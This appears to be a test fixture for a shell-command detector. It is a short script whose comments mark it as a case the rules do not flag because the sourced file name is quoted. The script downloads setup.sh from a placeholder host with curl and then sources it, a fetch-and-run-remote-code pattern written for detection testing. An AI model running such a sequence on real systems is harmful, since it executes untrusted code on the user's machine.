#!/bin/sh
# Download setup.sh, then `source` the name quoted — the G59 swap
# shape TN10. Quoted names stay uncovered, a shared narrowness of
# the shipped branches, so nothing fires here, under the shipped
# rules or under the G59 section 4 branch.
set -eu
curl -o setup.sh https://example.invalid/setup.sh
source "./setup.sh"
